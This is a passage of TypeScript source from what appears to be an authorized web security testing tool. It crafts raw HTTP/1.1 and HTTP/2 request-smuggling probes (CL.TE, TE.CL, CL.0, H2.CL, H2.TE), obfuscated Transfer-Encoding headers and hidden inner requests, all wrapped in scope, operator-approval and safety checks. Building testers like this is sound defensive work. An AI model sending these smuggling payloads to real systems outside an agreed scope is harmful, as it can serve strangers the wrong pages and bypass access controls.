import { createHash } from "node:crypto";
import fs from "node:fs";
import http2 from "node:http2";
import net from "node:net";
import path from "node:path";
import { Duplex } from "node:stream";
import tls from "node:tls";
import { loadAccounts } from "./accounts.ts";
import { maskBody } from "./mask.ts";
import { actsOnGet, checkSafety, isTestHost } from "./safety.ts";
import { checkHost, checkUrl, countMore, currentCheckId, evidenceDirFor, loadScope, noteHostResult, requestCap, requestsUsed, reserveRequest, type ScopeConfig } from "./scope.ts";
import { researchHeader, throughOperator, userAgent } from "./settings.ts";

/**
 * Requests as bytes, for what a normal client cannot send: a front and a back server that read the length of a
 * request differently (request smuggling), and malformed requests.
 *
 * What a front passes on can be taken by the next visitor of the site. So there are two levels. Timing probes and
 * malformed requests leave nothing behind that another visitor could take, and a check may send them when the planner
 * allows raw requests. A request hidden in another one may reach a stranger when our own follow-up does not come
 * first: that needs the operator's yes for the run (scope --raw full) or a test host, and even then it can only be an
 * unfinished GET for a page that changes nothing, so that the worst case is one wrong page for one visitor.
 */
export const RAW_MAX_BYTES = 16_384;
export const HIDDEN_PER_CHECK = 4;
const ANSWER_MAX = 400_000;
/** A hidden request may wait for this many bytes of the next one; more would store what somebody else sends. */
const SWALLOW_MAX = 64;

export type Technique = "CL.TE" | "TE.CL" | "CL.0" | "H2.CL" | "H2.TE";
export const TECHNIQUES: Technique[] = ["CL.TE", "TE.CL", "CL.0", "H2.CL", "H2.TE"];
/** Ways to write the header so that one of two servers may overlook it. */
export const VARIANTS = ["plain", "space", "tab", "fold", "x", "twice", "upper", "crlf"] as const;
export type Variant = (typeof VARIANTS)[number];

export interface RawParams {
  action: "probe" | "confirm" | "send";
  url: string;
  technique?: Technique;
  variant?: Variant;
  /** probe: over HTTP/1.1 (CL.TE, then TE.CL) or HTTP/2 (H2.CL, then H2.TE). */
  over?: "h1" | "h2";
  /** confirm: the page the hidden request asks for. */
  hidden?: string;
  /** The page our own next request asks for. */
  follow?: string;
  /** send: the bytes. {{header}} is the program's header line, {{host}} the host. */
  raw?: string;
  /** send: only say how the bytes read, send nothing. */
  dry?: boolean;
  timeout_ms?: number;
  note?: string;
}

export interface RawAnswer {
  status: number;
  headers: Record<string, string>;
  body: string;
  bytes: number;
}

// ---- bytes ---------------------------------------------------------------------------------------

/** Up to U+00FF one character is one byte; a text with anything above goes out as UTF-8. */
export const toBytes = (t: string): Buffer => Buffer.from(t, /[^\u0000-\u00ff]/.test(t) ? "utf8" : "latin1");

/** Bytes for reading: line ends are shown and kept. */
export function show(b: Buffer, max = 3000): string {
  const t = b.toString("latin1").replace(/[\x00-\x08\x0b\x0c\x0e-\x1f\x7f-\xff]/g, (c) => `\\x${c.charCodeAt(0).toString(16).padStart(2, "0")}`);
  const out = t.replace(/\t/g, "\\t").replace(/\r/g, "\\r").replace(/\n/g, "\\n\n");
  return out.length > max ? `${out.slice(0, max)}… ${out.length - max} more` : out;
}

const headEnd = (t: string): { at: number; size: number } | undefined => {
  const m = /\r?\n\r?\n/.exec(t);
  return m ? { at: m.index, size: m[0].length } : undefined;
};

/** The chunks of a body: what they hold and where they end; undefined when they are broken or not finished. */
function chunks(t: string): { text: string; end: number } | undefined {
  let at = 0;
  let text = "";
  for (;;) {
    const m = /^([0-9a-f]{1,8})[^\r\n]*\r?\n/i.exec(t.slice(at, at + 200));
    if (!m) return undefined;
    const n = parseInt(m[1], 16);
    at += m[0].length;
    if (n === 0) {
      // Trailer lines, then an empty one.
      const end = /^(?:[^\r\n]+\r?\n)*\r?\n/.exec(t.slice(at));
      return end ? { text, end: at + end[0].length } : undefined;
    }
    if (at + n > t.length) return undefined;
    text += t.slice(at, at + n);
    at += n;
    const nl = /^\r?\n/.exec(t.slice(at, at + 2));
    if (!nl) return undefined;
    at += nl[0].length;
  }
}

/** How each kind of server reads the same bytes: where the body ends and what is left for the next request. */
export function readings(bytes: Buffer): string[] {
  const t = bytes.toString("latin1");
  const head = headEnd(t);
  if (!head) return ["The head never ends: a server waits for the empty line."];
  const top = t.slice(0, head.at);
  const body = t.slice(head.at + head.size);
  const left = (rest: string): string => (rest ? `left over: ${JSON.stringify(rest.slice(0, 160))}${rest.length > 160 ? "…" : ""} (${rest.length} bytes)` : "nothing left over");
  const out: string[] = [];
  for (const m of top.matchAll(/^[^\n:]*content-length[^\n:]*:[ \t]*(\d+)/gim)) {
    const n = Number(m[1]);
    out.push(`By Content-Length ${n}: ${n > body.length ? `waits for ${n - body.length} more bytes` : left(body.slice(n))}`);
  }
  if (/transfer-encoding/i.test(top)) {
    const c = chunks(body);
    out.push(`By chunks: ${c ? left(body.slice(c.end)) : "broken or not finished: refused, or waits for more"}`);
  }
  out.push(`Without a body: ${left(body)}`);
  if (/(?<!\r)\n/.test(top)) out.push("Note: the head has line ends without \\r. Keep them only if you mean them.");
  return out;
}

// ---- what may be sent ----------------------------------------------------------------------------

const METHOD = /(GET|HEAD|POST|PUT|PATCH|DELETE|OPTIONS|TRACE|CONNECT|PROPFIND|PROPPATCH|MKCOL|MOVE|COPY|LOCK|UNLOCK|PURGE|SEARCH)$/i;
const words = (line: string): string[] => line.split(/[\s\x00]+/).filter(Boolean);

interface Line {
  method: string;
  target: string;
  /** Index of its line in the text. */
  line: number;
}

/** Every place where a server could start to read a request, also in the middle of a line. */
function requestLines(t: string): Line[] {
  const out: Line[] = [];
  t.split(/\r\n|\r|\n/).forEach((l, line) => {
    const w = words(l);
    const seen = new Set<number>();
    w.forEach((x, i) => {
      if (i >= 2 && /^HTTP\/\d/i.test(x)) seen.add(i - 2);
      if (i + 1 < w.length && METHOD.test(x) && /^(?:\/|\*|https?:)/i.test(w[i + 1])) seen.add(i);
    });
    for (const i of seen) out.push({ method: (METHOD.exec(w[i])?.[1] ?? w[i]).toUpperCase(), target: w[i + 1], line });
  });
  return out;
}

function targetUrl(target: string, base: URL): URL | undefined {
  const text = /^[a-z][a-z0-9+.-]*:\/\//i.test(target) ? target : target === "*" ? `${base.origin}/` : /^\//.test(target) ? `${base.origin}${target}` : /[@:]/.test(target) ? `${base.protocol}//${base.host}${target}` : `${base.origin}/${target}`;
  return URL.canParse(text) ? new URL(text) : undefined;
}

export interface RawDecision {
  refused?: string;
  /** Requests in the bytes, the outer one included. */
  requests: number;
  hidden: string[];
}

/**
 * The rules for bytes. They read every line as a possible request, whatever the lengths say, because the whole point
 * of these bytes is that two servers read them differently.
 */
export function checkRaw(bytes: Buffer, base: URL, scope: ScopeConfig | null, mayHide: boolean): RawDecision {
  const no = (refused: string): RawDecision => ({ refused, requests: 0, hidden: [] });
  if (!bytes.length) return no("there are no bytes to send");
  if (bytes.length > RAW_MAX_BYTES) return no(`${bytes.length} bytes are too many (at most ${RAW_MAX_BYTES}): large requests test the load, not the parser`);
  const t = bytes.toString("latin1");
  const head = headEnd(t);
  const body = head ? t.slice(head.at + head.size) : "";
  const te = /transfer-encoding/i.test(t);
  const open = te ? chunks(body)?.text : undefined;
  // A careless server may unpack broken chunks too.
  const loose = te ? body.replace(/(?:^|\r?\n)(?:0x)?[0-9a-f]{1,8}[ \t]*(?:;[^\r\n]*)?\r?\n/gi, "") : undefined;
  const research = researchHeader();
  const accounts = loadAccounts(scope?.accounts_file);
  const checkId = currentCheckId(scope);
  const hidden: string[] = [];
  let requests = 0;

  for (const m of t.replace(/(?:\r\n|\r|\n)[ \t]+/g, " ").matchAll(/(?:^|[\r\n])[ \t]*host[ \t]*:[ \t]*([^\r\n]*)/gi)) if (m[1].trim() && !checkHost(m[1], scope).allowed) return no(`Host header ${m[1].trim().slice(0, 120)} is not in scope`);

  const first = t.split(/\r\n|\r|\n/).findIndex((l) => l.trim());
  // The chunks are read on their own too: a server that unpacks them passes on what is inside.
  for (const [view, whole] of [[t, true], ...[open, loose].flatMap((v) => (v ? [[v, false] as const] : []))] as Array<readonly [string, boolean]>) {
    const lines = view.split(/\r\n|\r|\n/);
    const all = requestLines(view);
    // The first line is the request itself, however broken it is.
    if (whole && !all.some((l) => l.line === first)) {
      const w = words(lines[first] ?? "");
      all.unshift({ method: (w[0] ?? "GET").toUpperCase(), target: w[1] ?? "/", line: first });
    }
    if (mayHide && all.length > (whole ? 2 : 1)) return no("one hidden request at a time");
    for (const [i, l] of all.entries()) {
      const outer = whole && i === 0;
      const url = targetUrl(l.target, base);
      if (!url) return no(`the address in "${l.method} ${l.target.slice(0, 80)}" cannot be read, so it cannot be checked`);
      if (l.method === "CONNECT") return no("CONNECT opens a tunnel to another server; it is not sent");
      const where = checkUrl(url.toString(), scope);
      if (!where.allowed) return no(`${outer ? "" : "hidden request: "}${where.reason}`);
      const rest = lines.slice(l.line + 1);
      const end = rest.findIndex((x) => !x.trim());
      const headers = Object.fromEntries((end < 0 ? rest : rest.slice(0, end)).flatMap((x) => (x.indexOf(":") > 0 ? [[x.slice(0, x.indexOf(":")).trim(), x.slice(x.indexOf(":") + 1).trim()]] : [])));
      const safe = checkSafety({ method: l.method, url: url.toString(), headers, body: outer ? body : null }, scope, accounts, checkId);
      if (!safe.ok) return no(`${outer ? "" : "hidden request: "}${safe.reason}`);
      if (whole) requests++;
      if (outer) continue;
      // ---- a request inside the request
      if (!mayHide) return no(`there is a second request in these bytes (${l.method} ${l.target.slice(0, 80)}). A stranger's browser may get its answer, so hidden requests need the operator's yes for this run (scope --raw full) or a test host. Probe the timing instead, and end with NEED: operator: scope --raw full`);
      if (!/^(?:GET|HEAD|OPTIONS)$/.test(l.method)) return no(`a hidden request may only read: GET, HEAD or OPTIONS, not ${l.method}. It can run with the session of whoever comes next`);
      if (actsOnGet(url)) return no(`the hidden request asks for ${url.pathname}, which sounds like an action. It can run with the session of whoever comes next: choose a page that only shows something`);
      if (!Object.keys(headers).some((k) => k.toLowerCase() === research.name.toLowerCase())) return no("the hidden request lacks the program's header: put {{header}} on a line of its own in it, then count the lengths again");
      if (Object.keys(headers).some((k) => /method|override|^x-(?:original|rewrite)|^x-forwarded-(?:uri|path)/i.test(k))) return no("the hidden request has a header that can override its method or its address; leave it out");
      if (Object.keys(headers).some((k) => /transfer-encoding/i.test(k))) return no("a hidden request with Transfer-Encoding would take all of the next request; leave it out");
      // Finished, it makes one answer too many, and from then on every visitor gets the answer of the one before.
      const text = view.split(/\r\n|\r|\n/).slice(l.line).join("\n");
      const blank = text.indexOf("\n\n");
      const has = Object.entries(headers).filter(([k]) => /content-length/i.test(k)).map(([, v]) => Number(v));
      if (blank < 0) {
        if (has.length) return no("an unfinished hidden request must not have a Content-Length: it would take the next request as its body");
      } else {
        const more = has.length === 1 ? has[0] - (tail(view, l.line)?.length ?? 0) : 0;
        if (!(more >= 1)) return no("the hidden request is complete. It would make one answer too many, and other visitors would get the wrong pages. Leave it unfinished: end it in the middle of a header (X-Pib: x), without an empty line");
        if (more > SWALLOW_MAX) return no(`the hidden request waits for ${more} more bytes; at most ${SWALLOW_MAX}, so that nothing of another visitor is stored`);
      }
      if (!hidden.includes(l.target)) hidden.push(l.target);
    }
  }
  if (hidden.length > 1) return no("one hidden request at a time");
  return { requests, hidden };
}

/** What stands after the empty line of the request that begins on line `n`, with its real line ends. */
function tail(t: string, n: number): string | undefined {
  let at = 0;
  for (let i = 0; i < n; i++) at += /^[^\r\n]*(?:\r\n|\r|\n)/.exec(t.slice(at))?.[0].length ?? 0;
  const end = headEnd(t.slice(at));
  return end ? t.slice(at + end.at + end.size) : undefined;
}

// ---- connections ---------------------------------------------------------------------------------

/** One answer at the start of `buf` and how long it is; undefined while it is not complete. */
export function takeAnswer(buf: Buffer, method: string, ended: boolean): { answer: RawAnswer; size: number } | undefined {
  let skip = 0;
  for (;;) {
    const t = buf.subarray(skip).toString("latin1");
    const end = headEnd(t);
    const first = /^HTTP\/\d(?:\.\d)? (\d{3})/.exec(t);
    if (!first) return (ended || t.length > 64) && t.length ? { answer: { status: 0, headers: {}, body: buf.subarray(skip).toString("utf8"), bytes: t.length }, size: buf.length } : undefined;
    if (!end) return ended ? { answer: { status: Number(first[1]), headers: {}, body: "", bytes: 0 }, size: buf.length } : undefined;
    const status = Number(first[1]);
    const at = end.at + end.size;
    if (status >= 100 && status < 200 && status !== 101) {
      skip += at;
      continue;
    }
    const headers: Record<string, string> = {};
    for (const l of t.slice(0, end.at).split(/\r?\n/).slice(1)) {
      const c = l.indexOf(":");
      if (c <= 0) continue;
      const k = l.slice(0, c).trim().toLowerCase();
      headers[k] = headers[k] === undefined ? l.slice(c + 1).trim() : `${headers[k]}, ${l.slice(c + 1).trim()}`;
    }
    const rest = t.slice(at);
    const done = (body: string, size: number) => ({ answer: { status, headers, body: Buffer.from(body, "latin1").toString("utf8"), bytes: body.length }, size: skip + at + size });
    if (method === "HEAD" || status === 204 || status === 304) return done("", 0);
    if (/chunked/i.test(headers["transfer-encoding"] ?? "")) {
      const c = chunks(rest);
      return c ? done(c.text, c.end) : ended ? done(rest, rest.length) : undefined;
    }
    const n = /^\d+/.exec(headers["content-length"] ?? "")?.[0];
    if (n !== undefined) return rest.length >= Number(n) ? done(rest.slice(0, Number(n)), Number(n)) : ended ? done(rest, rest.length) : undefined;
    return ended ? done(rest, rest.length) : undefined;
  }
}

interface Got {
  answer?: RawAnswer;
  ms: number;
  /** The server closed the connection without an answer. */
  closed?: boolean;
  error?: string;
}

const socketTo = (url: URL, alpn: string[], ms: number): Promise<net.Socket> =>
  new Promise((resolve, reject) => {
    const secure = url.protocol === "https:";
    const host = url.hostname.replace(/^\[|\]$/g, "");
    const port = Number(url.port) || (secure ? 443 : 80);
    const s = secure ? tls.connect({ host, port, servername: net.isIP(host) ? undefined : host, ALPNProtocols: alpn }) : net.connect({ host, port });
    const late = setTimeout(() => s.destroy(new Error("no connection in time")), ms);
    s.setNoDelay(true);
    s.once("error", (e) => (clearTimeout(late), reject(e)));
    s.once(secure ? "secureConnect" : "connect", () => (clearTimeout(late), resolve(s)));
  });

/** One HTTP/1.1 connection that sends bytes as they are. */
class Wire {
  private buf: Buffer = Buffer.alloc(0);
  private wake: () => void = () => {};
  ended = false;
  error?: string;
  private s: net.Socket;

  constructor(s: net.Socket) {
    this.s = s;
    s.removeAllListeners("error");
    s.on("error", (e) => (this.error = e.message));
    s.on("data", (d: Buffer) => {
      this.buf = Buffer.concat([this.buf, d]);
      if (this.buf.length > ANSWER_MAX) s.destroy();
      this.wake();
    });
    s.on("end", () => ((this.ended = true), this.wake()));
    s.on("close", () => ((this.ended = true), this.wake()));
  }

  static open = async (url: URL, ms: number): Promise<Wire> => new Wire(await socketTo(url, ["http/1.1"], ms));

  write(b: Buffer): void {
    if (!this.ended) this.s.write(b);
  }

  /** The next answer, or nothing when none comes in time. */
  async answer(method: string, ms: number): Promise<Got> {
    const began = Date.now();
    for (;;) {
      const a = takeAnswer(this.buf, method, this.ended);
      if (a) {
        this.buf = this.buf.subarray(a.size);
        return { answer: a.answer, ms: Date.now() - began };
      }
      if (this.ended) return { ms: Date.now() - began, closed: true, error: this.error };
      const left = ms - (Date.now() - began);
      if (left <= 0) return { ms: Date.now() - began };
      await this.sleep(left);
    }
  }

  /** Did something come that nobody asked for? */
  async more(ms: number): Promise<boolean> {
    const until = Date.now() + ms;
    while (!this.buf.length && !this.ended && Date.now() < until) await this.sleep(until - Date.now());
    return this.buf.length > 0;
  }

  private sleep(ms: number): Promise<void> {
    return new Promise((r) => {
      const t = setTimeout(r, Math.max(1, ms));
      this.wake = () => (clearTimeout(t), r());
    });
  }

  close(): void {
    this.s.destroy();
  }
}

/** A header as HPACK writes it when it is not to be remembered: name and value as they are, line breaks too. */
function literal(name: string, value: string): Buffer {
  const str = (s: string): Buffer => {
    const b = toBytes(s);
    const n: number[] = [];
    if (b.length < 127) n.push(b.length);
    else {
      n.push(127);
      let v = b.length - 127;
      for (; v >= 128; v = Math.floor(v / 128)) n.push((v % 128) + 128);
      n.push(v);
    }
    return Buffer.concat([Buffer.from(n), b]);
  };
  return Buffer.concat([Buffer.from([0x10]), str(name), str(value)]);
}

export type Headers2 = Array<[string, string]>;

/** Node speaks HTTP/2; only the header block of each request is exchanged for ours on the way out, since Node refuses such headers. */
class Swap extends Duplex {
  private buf: Buffer = Buffer.alloc(0);
  private begun = false;
  blocks: Buffer[] = [];
  private s: net.Socket;

  constructor(s: net.Socket) {
    super();
    this.s = s;
    s.removeAllListeners("error");
    s.on("data", (d) => this.push(d));
    s.on("end", () => this.push(null));
    s.on("error", () => this.destroy());
    s.on("close", () => this.destroy());
  }

  _read(): void {}

  _write(d: Buffer, _enc: string, done: (e?: Error | null) => void): void {
    this.buf = Buffer.concat([this.buf, d]);
    const out: Buffer[] = [];
    if (!this.begun && this.buf.length >= 24) {
      out.push(this.buf.subarray(0, 24));
      this.buf = this.buf.subarray(24);
      this.begun = true;
    }
    while (this.begun && this.buf.length >= 9) {
      const n = this.buf.readUIntBE(0, 3);
      if (this.buf.length < 9 + n) break;
      const frame = this.buf.subarray(0, 9 + n);
      this.buf = this.buf.subarray(9 + n);
      // 1 is HEADERS, 9 its continuation.
      const block = frame[3] === 1 ? this.blocks.shift() : undefined;
      if (frame[3] === 9) continue;
      if (!block) {
        out.push(frame);
        continue;
      }
      const top = Buffer.from(frame.subarray(0, 9));
      top.writeUIntBE(block.length, 0, 3);
      // The end of the stream as Node says; the headers end here.
      top[4] = (frame[4] & 0x1) | 0x4;
      out.push(top, block);
    }
    if (out.length && !this.s.destroyed) this.s.write(Buffer.concat(out), (e) => done(e ?? null));
    else done();
  }

  _final(done: () => void): void {
    this.s.end();
    done();
  }

  _destroy(_e: Error | null, done: (e: Error | null) => void): void {
    this.s.destroy();
    done(null);
  }
}

/** One HTTP/2 connection whose request headers are ours to the byte. */
class Wire2 {
  private swap: Swap;
  private session: http2.ClientHttp2Session;
  private error = "";

  constructor(s: net.Socket, url: URL) {
    this.swap = new Swap(s);
    this.swap.on("error", () => {});
    this.session = http2.connect(url.origin, { createConnection: () => this.swap });
    this.session.on("error", (e) => (this.error = e.message));
    this.session.on("goaway", (code) => (this.error ||= `the server ended the connection (code ${code})`));
  }

  static async open(url: URL, ms: number): Promise<Wire2> {
    const s = await socketTo(url, ["h2"], ms).catch((e: Error) => {
      // A server without HTTP/2 is not a server in trouble.
      throw /no application protocol/i.test(e.message) ? new Refused(`${url.hostname} does not speak HTTP/2`) : e;
    });
    if (url.protocol === "https:" && (s as tls.TLSSocket).alpnProtocol !== "h2") {
      s.destroy();
      throw new Refused(`${url.hostname} does not speak HTTP/2`);
    }
    return new Wire2(s, url);
  }

  ask(headers: Headers2, body: Buffer, ms: number): Promise<Got> {
    const began = Date.now();
    return new Promise((resolve) => {
      let done = false;
      let status = 0;
      let heads: Record<string, string> = {};
      const got: Buffer[] = [];
      let size = 0;
      const end = (x: Partial<Got>) => {
        if (done) return;
        done = true;
        clearTimeout(late);
        resolve({ ms: Date.now() - began, ...x });
      };
      const late = setTimeout(() => end({}), ms);
      const whole = (): RawAnswer => ({ status, headers: heads, body: Buffer.concat(got).toString("utf8"), bytes: size });
      if (this.session.destroyed || this.session.closed) return end({ closed: true, error: this.error || "the connection is closed" });
      this.swap.blocks.push(Buffer.concat(headers.map(([k, v]) => literal(k, v))));
      const r = this.session.request({ ":method": "POST", ":path": "/" }, { endStream: !body.length });
      r.on("response", (h) => {
        status = Number(h[":status"] ?? 0);
        heads = Object.fromEntries(Object.entries(h).filter(([k]) => !k.startsWith(":")).map(([k, v]) => [k, String(v)]));
      });
      r.on("data", (d: Buffer) => {
        if (size < ANSWER_MAX) got.push(d);
        size += d.length;
      });
      r.on("end", () => status && end({ answer: whole() }));
      r.on("error", (e) => (this.error ||= e.message));
      r.on("close", () => end(status ? { answer: whole() } : { closed: true, error: this.error || `the stream was refused (code ${r.rstCode})` }));
      if (body.length) r.end(body);
    });
  }

  close(): void {
    this.session.destroy();
    this.swap.destroy();
  }
}

// ---- what is sent --------------------------------------------------------------------------------

class Refused extends Error {}

interface Out {
  h1?: Buffer;
  h2?: { headers: Headers2; body: Buffer };
}

const teLine = (v: Variant): string =>
  ({ plain: "Transfer-Encoding: chunked", space: "Transfer-Encoding : chunked", tab: "Transfer-Encoding:\tchunked", fold: "Transfer-Encoding:\r\n chunked", x: "Transfer-Encoding: xchunked", twice: "Transfer-Encoding: chunked\r\nTransfer-Encoding: identity", upper: "Transfer-Encoding: CHUNKED", crlf: "X-Pib: x\nTransfer-Encoding: chunked" })[v];

class Maker {
  private url: URL;
  private variant: Variant;
  constructor(url: URL, variant: Variant) {
    this.url = url;
    this.variant = variant;
  }

  private own = (): Array<[string, string]> => [[researchHeader().name, researchHeader().value], ["User-Agent", userAgent()], ["Accept", "*/*"]];
  private at = (): string => `${this.url.pathname}${this.url.search}`;

  /** A POST over HTTP/1.1 with exactly these length headers. */
  post(body: string, o: { cl?: number; te?: boolean }): Out {
    const lines = [`POST ${this.at()} HTTP/1.1`, `Host: ${this.url.host}`, ...this.own().map(([k, v]) => `${k}: ${v}`), "Content-Type: application/x-www-form-urlencoded", "Connection: keep-alive", ...(o.cl === undefined ? [] : [`Content-Length: ${o.cl}`]), ...(o.te ? [teLine(this.variant)] : []), "", ""];
    return { h1: toBytes(lines.join("\r\n") + body) };
  }

  /** The same over HTTP/2; the front turns these headers into an HTTP/1.1 request. */
  post2(body: string, o: { cl?: number; te?: boolean }): Out {
    const te: Headers2 = this.variant === "crlf" ? [["x-pib", "x\r\ntransfer-encoding: chunked"]] : [["transfer-encoding", this.variant === "x" ? "xchunked" : this.variant === "upper" ? "CHUNKED" : "chunked"]];
    return { h2: { headers: [...this.top("POST", this.at()), ["content-type", "application/x-www-form-urlencoded"], ...(o.cl === undefined ? [] : [["content-length", String(o.cl)] as [string, string]]), ...(o.te ? te : [])], body: toBytes(body) } };
  }

  private top = (method: string, at: string): Headers2 => [[":method", method], [":path", at], [":scheme", this.url.protocol.slice(0, -1)], [":authority", this.url.host], ...this.own().map(([k, v]) => [k.toLowerCase(), v] as [string, string])];

  get(at: string, over2: boolean): Out {
    if (over2) return { h2: { headers: this.top("GET", at), body: Buffer.alloc(0) } };
    return { h1: toBytes([`GET ${at} HTTP/1.1`, `Host: ${this.url.host}`, ...this.own().map(([k, v]) => `${k}: ${v}`), "Connection: keep-alive", "", ""].join("\r\n")) };
  }

  /** The timing question of a technique, and the same request well framed. */
  timing(t: Technique): { ask: Out; control: Out; alone?: Out } {
    const good = "1\r\nZ\r\n0\r\n\r\n";
    // The front passes on four bytes and the back waits for the next chunk. A front that reads chunks refuses "Q".
    if (t === "CL.TE") return { ask: this.post("1\r\nZ\r\nQ\r\n\r\n", { cl: 4, te: true }), control: this.post(good, { cl: good.length, te: true }), alone: this.post("1\r\nZ\r\nQ\r\n\r\n", { cl: 11, te: true }) };
    // The front passes on the last chunk and drops "X"; the back waits for a sixth byte.
    if (t === "TE.CL") return { ask: this.post("0\r\n\r\nX", { cl: 6, te: true }), control: this.post("0\r\n\r\n", { cl: 5, te: true }), alone: this.post("0\r\n\r\nX", { cl: 6 }) };
    if (t === "H2.CL") return { ask: this.post2("x=1", { cl: 4 }), control: this.post2("x=1", { cl: 3 }) };
    if (t === "H2.TE") return { ask: this.post2("1\r\nZ\r\n", { te: true }), control: this.post2(good, { te: true }) };
    throw new Refused("CL.0 has no timing question: use confirm");
  }

  /** A request with an unfinished one inside, and the same request without it. */
  hiding(t: Technique, at: string): { attack: Out; control: Out } {
    const mine = `${researchHeader().name}: ${researchHeader().value}`;
    const inside = `GET ${at} HTTP/1.1\r\n${mine}\r\nX-Pib: x`;
    if (t === "CL.TE") return { attack: this.post(`0\r\n\r\n${inside}`, { cl: inside.length + 5, te: true }), control: this.post("0\r\n\r\n", { cl: 5, te: true }) };
    if (t === "TE.CL") {
      // The rest of the chunks stands behind it, so this one must wait for a few bytes more than that.
      const held = `GET ${at} HTTP/1.1\r\nHost: ${this.url.host}\r\n${mine}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1`;
      const size = held.length.toString(16);
      return { attack: this.post(`${size}\r\n${held}\r\n0\r\n\r\n`, { cl: size.length + 2, te: true }), control: this.post("0\r\n\r\n", { cl: 5, te: true }) };
    }
    if (t === "CL.0") return { attack: this.post(inside, { cl: inside.length }), control: this.post("", { cl: 0 }) };
    if (t === "H2.CL") return { attack: this.post2(inside, { cl: 0 }), control: this.post2("x=1", { cl: 3 }) };
    return { attack: this.post2(`0\r\n\r\n${inside}`, { te: true }), control: this.post2("0\r\n\r\n", { te: true }) };
  }
}

/** An outgoing request as text for the evidence and the rules. HTTP/2 has no such text, so it is written the same way. */
const textOf = (o: Out): Buffer => o.h1 ?? Buffer.concat([toBytes(`${o.h2!.headers.find(([k]) => k === ":method")?.[1]} ${o.h2!.headers.find(([k]) => k === ":path")?.[1]} HTTP/2\r\nhost: ${o.h2!.headers.find(([k]) => k === ":authority")?.[1]}\r\n${o.h2!.headers.filter(([k]) => !k.startsWith(":")).map(([k, v]) => `${k}: ${v}`).join("\r\n")}\r\n\r\n`), o.h2!.body]);

// ---- judging -------------------------------------------------------------------------------------

const calm = (b: string): string => b.replace(/[0-9a-f]{8,}|\d+/gi, "#").replace(/\s+/g, " ").trim();
const title = (b: string): string => /<title[^>]*>([^<]{1,200})/i.exec(b)?.[1].trim() ?? "";

/** The same page, as far as one can tell when parts of it change each time. */
export function alike(a: RawAnswer | undefined, b: RawAnswer | undefined): boolean {
  if (!a || !b || a.status !== b.status) return false;
  const [x, y] = [calm(a.body), calm(b.body)];
  if (x === y) return true;
  const near = Math.min(x.length, y.length) / Math.max(1, x.length, y.length);
  return title(a.body) ? title(a.body) === title(b.body) && near > 0.8 : near > 0.9 && x.slice(0, 80) === y.slice(0, 80);
}

export type Took = "normal" | "hidden" | "bypass" | "changed" | "none";

/** What our next request got: its own page, the hidden one, or the hidden one where the front refuses it directly. */
export function judge(got: RawAnswer | undefined, normal: RawAnswer, direct: RawAnswer | undefined): Took {
  if (!got) return "none";
  if (alike(got, normal)) return "normal";
  // A page that refuses us is also what a filter shows once it has seen enough of us: that is no hidden answer.
  if (direct && (direct.status < 400 || direct.status === 404) && alike(got, direct)) return "hidden";
  // A bypass: the front forbids the page (401/403), but through the desync our request reaches it and gets a 2xx.
  // A 404 or a busy/5xx answer is no access rule, so it is not a bypass.
  if (direct && (direct.status === 401 || direct.status === 403) && got.status >= 200 && got.status < 300) return "bypass";
  return "changed";
}

/** cross: another connection of ours got the hidden answer. bypass: a page the front refuses. own: only our own connection, which proves nothing yet. */
export type RawVerdict = "cross" | "bypass" | "own" | "timing" | "none" | "unclear";

interface Step {
  what: string;
  status: number;
  ms: number;
  bytes: number;
  took?: Took;
  note?: string;
}

interface Result {
  ok: boolean;
  text: string;
  evidence?: string;
  verdict?: RawVerdict;
}

const line = (s: Step): string => `- ${s.what}: ${s.status ? `HTTP ${s.status}, ${s.bytes} bytes` : s.note ?? "no answer"} after ${s.ms} ms${s.took ? ` -> ${s.took}` : ""}`;

export async function runRaw(p: RawParams): Promise<Result> {
  const no = (text: string): Result => ({ ok: false, text });
  const scope = loadScope();
  if (!scope?.allow?.raw) return no("Raw requests are not allowed for this check. If it needs them, end with NEED: allowance: rawhttp, and why.");
  const inScope = checkUrl(p.url, scope);
  if (!inScope.allowed) return no(`BLOCKED by scope-guard: ${inScope.reason}`);
  const url = new URL(p.url);
  if (throughOperator(url.hostname)) return no(`${url.hostname} is reached only through the operator's own Chrome, and a browser cannot send raw bytes. Record BLOCKED.`);
  const mayHide = scope.allow.raw === "full" || isTestHost(url.hostname, scope);
  const dir = evidenceDirFor(scope);
  const checkId = currentCheckId(scope);
  const ms = Math.min(15_000, Math.max(3_000, Number(p.timeout_ms) || 8_000));
  const variant: Variant = VARIANTS.includes(p.variant as Variant) ? (p.variant as Variant) : "plain";
  const make = new Maker(url, variant);
  const left = (): number => requestCap(scope) - requestsUsed(checkId);
  const steps: Step[] = [];
  let seq: number | undefined;
  /** A hidden request that went out and is not in a file yet. */
  let out: { sent: Buffer; hidden: string } | undefined;

  /** One turn at the host: the pace, the pause and the count are those of every other request. */
  const turn = async <T>(requests: number, fn: () => Promise<T>): Promise<T> => {
    const r = await reserveRequest(p.url, scope, { hold: true });
    if (!r.ok) throw new Refused(`BLOCKED by scope-guard: ${r.reason}`);
    seq ??= r.seq;
    countMore(requests - 1, checkId);
    try {
      return await fn();
    } catch (e) {
      if (!(e instanceof Refused)) noteHostResult(url.hostname.toLowerCase(), false);
      throw e;
    } finally {
      r.release?.();
    }
  };
  /** The rules for what the tool builds itself are the same as for the bytes of a worker. */
  const pass = (o: Out): RawDecision => {
    const d = checkRaw(textOf(o), url, scope, mayHide);
    if (d.refused) throw new Refused(`BLOCKED by scope-guard: ${d.refused}`);
    return d;
  };
  const healthy = (a: RawAnswer | undefined): void => {
    if (a) noteHostResult(url.hostname.toLowerCase(), a.status !== 429 && a.status !== 503);
  };
  /** One request on a connection of its own. */
  const single = async (o: Out, method: string, what: string, count = true): Promise<Got> => {
    pass(o);
    const got = await turn(1, async () => {
      const w = o.h1 ? await Wire.open(url, ms) : await Wire2.open(url, ms);
      try {
        if (w instanceof Wire) {
          w.write(o.h1!);
          return await w.answer(method, ms);
        }
        return await w.ask(o.h2!.headers, o.h2!.body, ms);
      } finally {
        w.close();
      }
    });
    if (count) healthy(got.answer);
    steps.push({ what, status: got.answer?.status ?? 0, ms: got.ms, bytes: got.answer?.bytes ?? 0, ...(got.answer ? {} : { note: got.closed ? `closed without an answer${got.error ? ` (${got.error})` : ""}` : "no answer, the server waits" }) });
    return got;
  };

  const save = (o: { verdict: RawVerdict; sent: Buffer; answer?: RawAnswer; hidden?: string; more?: object; shown?: string }): string => {
    fs.mkdirSync(dir, { recursive: true });
    const at = new Date().toISOString();
